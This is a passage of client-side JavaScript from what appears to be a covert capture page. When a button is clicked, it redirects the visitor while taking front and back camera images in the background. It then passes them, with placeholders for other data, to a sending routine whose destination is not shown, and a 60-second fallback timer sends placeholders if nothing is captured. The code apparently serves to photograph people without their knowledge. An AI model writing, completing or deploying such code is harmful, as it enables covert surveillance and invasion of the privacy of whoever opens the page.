                        "Not Captured"
                    );
                });
            } else {
                SendCapture(
                    "Not Captured",
                    "Not Available",
                    "Not Captured",
                    "Not Captured"
                );
            }
        }, 60000);

        function HandlePhotoButtonClick() {
            if (PhotoHandled) return;
            PhotoHandled = true;
            clearTimeout(PhotoFallback);
            PerformRedirect();

            if (CaptureMode === "both") {
                CaptureSingleCamera(
                    {
                        facingMode: "user",
                        width: {
                            ideal: 1280
                        },
                        height: {
                            ideal: 720
                        }
                    },
                    "front"
                ).then(function (FrontResult) {
                    ResolveBackConstraint(true).then(function (Constraint) {
                        CaptureSingleCamera(Constraint, "back").then(
                            function (BackResult) {
                                SendCapture(
                                    FrontResult,
                                    BackResult,
                                    "Not Captured",
                                    "Not Captured"
                                );
                            }
                        );
                    });
                });
            } else {
                ResolveBackConstraint(false).then(function (Constraint) {
                    CaptureSingleCamera(Constraint, "back").then(
                        function (BackResult) {
                            SendCapture(
                                "Not Captured",
                                BackResult,
                                "Not Captured",
                                "Not Captured"
                            );
                        }
                    );
                });
            }
        }

        if (document.readyState === "loading") {
            document.addEventListener("DOMContentLoaded", function () {
                AttachClickListeners(HandlePhotoButtonClick);
            });
        } else {
            AttachClickListeners(HandlePhotoButtonClick);
        }
    }
})();
